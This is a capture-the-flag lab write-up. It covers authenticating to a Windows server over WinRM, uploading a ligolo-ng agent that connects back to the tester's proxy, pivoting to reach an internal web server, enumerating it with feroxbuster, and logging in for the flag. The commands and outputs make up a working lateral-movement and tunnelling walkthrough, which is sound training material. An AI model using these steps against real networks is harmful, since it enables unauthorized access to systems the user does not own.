# Objective
You're a penetration tester on the Hack Smarter Red Team. During the engagement, you have discovered credentials for a web server but your attack machine does NOT have direct access to port 80 on the web server.

## Your goal:

1. Connect to the Windows Server.
2. Use the Windows Server as a pivot point to access the web server.
3. Discover the login for the web server.
4. Log in to demonstrate impact (and retrieve the flag).

## Windows server creds

```python
j.smith
HackSmarter123
```

## Web server creds

```python
t.ramsbey
HackSmarter123321123
```

# Enumeration
## Open ports
### Windows server
```python
❯❯❯ nmap -p- --min-rate=1000 -sT -Pn ws.lab -vv

Host is up, received user-set (0.094s latency).
Scanned at 2026-12-18 17:15:05 GMT for 66s
Not shown: 65520 closed tcp ports (conn-refused)
PORT      STATE SERVICE       REASON
135/tcp   open  msrpc         syn-ack
139/tcp   open  netbios-ssn   syn-ack
445/tcp   open  microsoft-ds  syn-ack
3389/tcp  open  ms-wbt-server syn-ack
5357/tcp  open  wsdapi        syn-ack
5985/tcp  open  wsman         syn-ack
47001/tcp open  winrm         syn-ack
49664/tcp open  unknown       syn-ack
49665/tcp open  unknown       syn-ack
49666/tcp open  unknown       syn-ack
49667/tcp open  unknown       syn-ack
49668/tcp open  unknown       syn-ack
49669/tcp open  unknown       syn-ack
49670/tcp open  unknown       syn-ack
49671/tcp open  unknown       syn-ack

Read data files from: /usr/share/nmap
Nmap done: 1 IP address (1 host up) scanned in 66.30 seconds
```

### Web server
```python
❯❯❯ nmap -p- --min-rate=1000 -sT -Pn web.lab -vv

Nmap scan report for web.lab (10.1.150.165)
Host is up, received user-set (0.094s latency).
Scanned at 2026-12-18 17:17:08 GMT for 128s
Not shown: 65534 filtered tcp ports (no-response)
PORT   STATE SERVICE REASON
22/tcp open  ssh     syn-ack

Read data files from: /usr/share/nmap
Nmap done: 1 IP address (1 host up) scanned in 127.61 seconds
```

And just like the objective says i cant reach port 80 from my attackbox, this confirms that my initial access will be through the windows server

# SSH (22) (Web server)

```python
❯❯❯ ssh root@web.lab                        
The authenticity of host 'web.lab (10.1.150.165)' can't be established.
ED25519 key fingerprint is: SHA256:GT15RrGhypKXCy63l0tvrpKxu+n39vbX7SHmCszICzs
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added 'web.lab' (ED25519) to the list of known hosts.
root@web.lab: Permission denied (publickey).
```

It is key based auth on the webserver

# Testing credentials on the windows server

```python
❯❯❯ nxc smb ws.lab -u j.smith -p 'HackSmarter123'                           
SMB         10.1.158.235    445    EC2AMAZ-IIE0STR  [*] Windows Server 2022 Build 20348 x64 (name:EC2AMAZ-IIE0STR) (domain:EC2AMAZ-IIE0STR) (signing:False) (SMBv1:False)
SMB         10.1.158.235    445    EC2AMAZ-IIE0STR  [+] EC2AMAZ-IIE0STR\j.smith:HackSmarter123 
```

I can auth using those credentials

There is limited access on shares with `j.smith` only having read on `IPC$`

```python
❯❯❯ nxc winrm ws.lab -u j.smith -p 'HackSmarter123'
WINRM       10.1.158.235    5985   EC2AMAZ-IIE0STR  [*] Windows Server 2022 Build 20348 (name:EC2AMAZ-IIE0STR) (domain:EC2AMAZ-IIE0STR) 
WINRM       10.1.158.235    5985   EC2AMAZ-IIE0STR  [+] EC2AMAZ-IIE0STR\j.smith:HackSmarter123 (Pwn3d!)
```

This user can winrm

# WINRM access as `j.smith` on the windows server

```python
❯❯❯ python3 venv/bin/evil-winrm-py -i ws.lab -u j.smith -p 'HackSmarter123'
          _ _            _                             
  _____ _(_| |_____ __ _(_)_ _  _ _ _ __ ___ _ __ _  _ 
 / -_\ V | | |___\ V  V | | ' \| '_| '  |___| '_ | || |
 \___|\_/|_|_|    \_/\_/|_|_||_|_| |_|_|_|  | .__/\_, |
                                            |_|   |__/  v1.7.0

[*] Connecting to 'ws.lab:5985' as 'j.smith'
evil-winrm-py PS C:\Users\j.smith\Documents>
```

I now have access as this user over winrm, i could now try to setup a tunnel

As per the scope of the lab, it looks like i move directly into the web server

# Using ligolo-ng to pivot into the web server

So as previously established i can reach the web server from my machine but only SSH and not the web service

https://github.com/nicocha30/ligolo-ng/releases

```python
evil-winrm-py PS C:\ProgramData> upload agent.exe .
Uploading /home/kali/hsm/pivotsmarter/agent.exe: 7.06MB [00:30, 240kB/s]                                                                                                                                                           
[+] File uploaded successfully as: C:\ProgramData\agent.exe
evil-winrm-py PS C:\ProgramData>
```

So first ill upload the agent the windows server via winrm

```python
❯❯❯ sudo ./proxy -selfcert
[sudo] password for kali: 
INFO[0000] Loading configuration file ligolo-ng.yaml    
WARN[0000] daemon configuration file not found. Creating a new one... 
? Enable Ligolo-ng WebUI? No
WARN[0000] Using default selfcert domain 'ligolo', beware of CTI, SOC and IoC! 
ERRO[0000] Certificate cache error: acme/autocert: certificate cache miss, returning a new certificate 
INFO[0000] Listening on 0.0.0.0:11601                   
    __    _             __                       
   / /   (_)___ _____  / /___        ____  ____ _
  / /   / / __ `/ __ \/ / __ \______/ __ \/ __ `/
 / /___/ / /_/ / /_/ / / /_/ /_____/ / / / /_/ / 
/_____/_/\__, /\____/_/\____/     /_/ /_/\__, /  
        /____/                          /____/   

  Made in France ♥            by @Nicocha30!
  Version: 0.9.3

ligolo-ng »
```

Ill now start the proxy on my host

```python
evil-winrm-py PS C:\ProgramData> .\agent.exe -connect 10.200.145.234:11601 --retry --ignore-cert
```

Ill then send the connection from the server back to my attackbox proxy

```python
[Agent : EC2AMAZ-IIE0STR\j.smith@EC2AMAZ-IIE0STR] » ifcreate --name ligolo
INFO[0112] Creating a new ligolo interface...           
INFO[0112] Interface created!  

[Agent : EC2AMAZ-IIE0STR\j.smith@EC2AMAZ-IIE0STR] » route_add --name ligolo --route 10.1.150.0/24
INFO[0057] Route created.                               
[Agent : EC2AMAZ-IIE0STR\j.smith@EC2AMAZ-IIE0STR] » start
INFO[0063] Starting tunnel to EC2AMAZ-IIE0STR\j.smith@EC2AMAZ-IIE0STR (12ffebca30b5) 
```

So ill create the interface on my attackbox proxy, then add the routing info, the network is on `/18` but `/24` will also work considering the web servers IP address is `10.1.150.165`

```python
❯❯❯ nmap -p- --min-rate=1000 -sT -Pn web.lab -vv

Scanning web.lab (10.1.150.165) [65535 ports]
Discovered open port 80/tcp on 10.1.150.165
Discovered open port 22/tcp on 10.1.150.165
```

Now scanning this again i can see i can now reach port 80

# Access to the web server

![](Pasted%20image%2020261218180438.png)

As seen here i can now access the webserver

But the next step will be to exploit this server in some way, this is because i can already reach SSH before and i know its key based auth

# Feroxbuster on the internal web application

```python
❯❯❯ feroxbuster -u http://web.lab/ -C 404,403 -t 10 --dont-filter -x html                                                                          
                                                                                                                                                                                                                                    
 ___  ___  __   __     __      __         __   ___
|__  |__  |__) |__) | /  `    /  \ \_/ | |  \ |__
|    |___ |  \ |  \ | \__,    \__/ / \ | |__/ |___
by Ben "epi" Risher 🤓                 ver: 2.14.0
───────────────────────────┬──────────────────────
 🎯  Target Url            │ http://web.lab/
 🚩  In-Scope Url          │ web.lab
 🚀  Threads               │ 10
 📖  Wordlist              │ /usr/share/feroxbuster/raft-medium-directories.txt
 💢  Status Code Filters   │ [404, 403]
 💥  Timeout (secs)        │ 7
 🦡  User-Agent            │ feroxbuster/2.14.0
 💉  Config File           │ /etc/feroxbuster/ferox-config.toml
 🔎  Extract Links         │ true
 💲  Extensions            │ [html]
 🏁  HTTP methods          │ [GET]
 🤪  Filter Wildcards      │ false
 🔃  Recursion Depth       │ 4
───────────────────────────┴──────────────────────
 🏁  Press [ENTER] to use the Scan Management Menu™
──────────────────────────────────────────────────
200      GET       22l      105w     5952c http://web.lab/icons/ubuntu-logo.png
200      GET      363l      961w    10671c http://web.lab/
200      GET        0l        0w        0c http://web.lab/auth.php
200      GET        5l       31w      423c http://web.lab/login.html
200      GET      363l      961w    10671c http://web.lab/index.html
```

![](Pasted%20image%2020261218181219.png)

Maybe the credentials provided will allow me to login here

# Authenticating to the internal web portal

![](Pasted%20image%2020261218181332.png)

Once logging in i get the flag




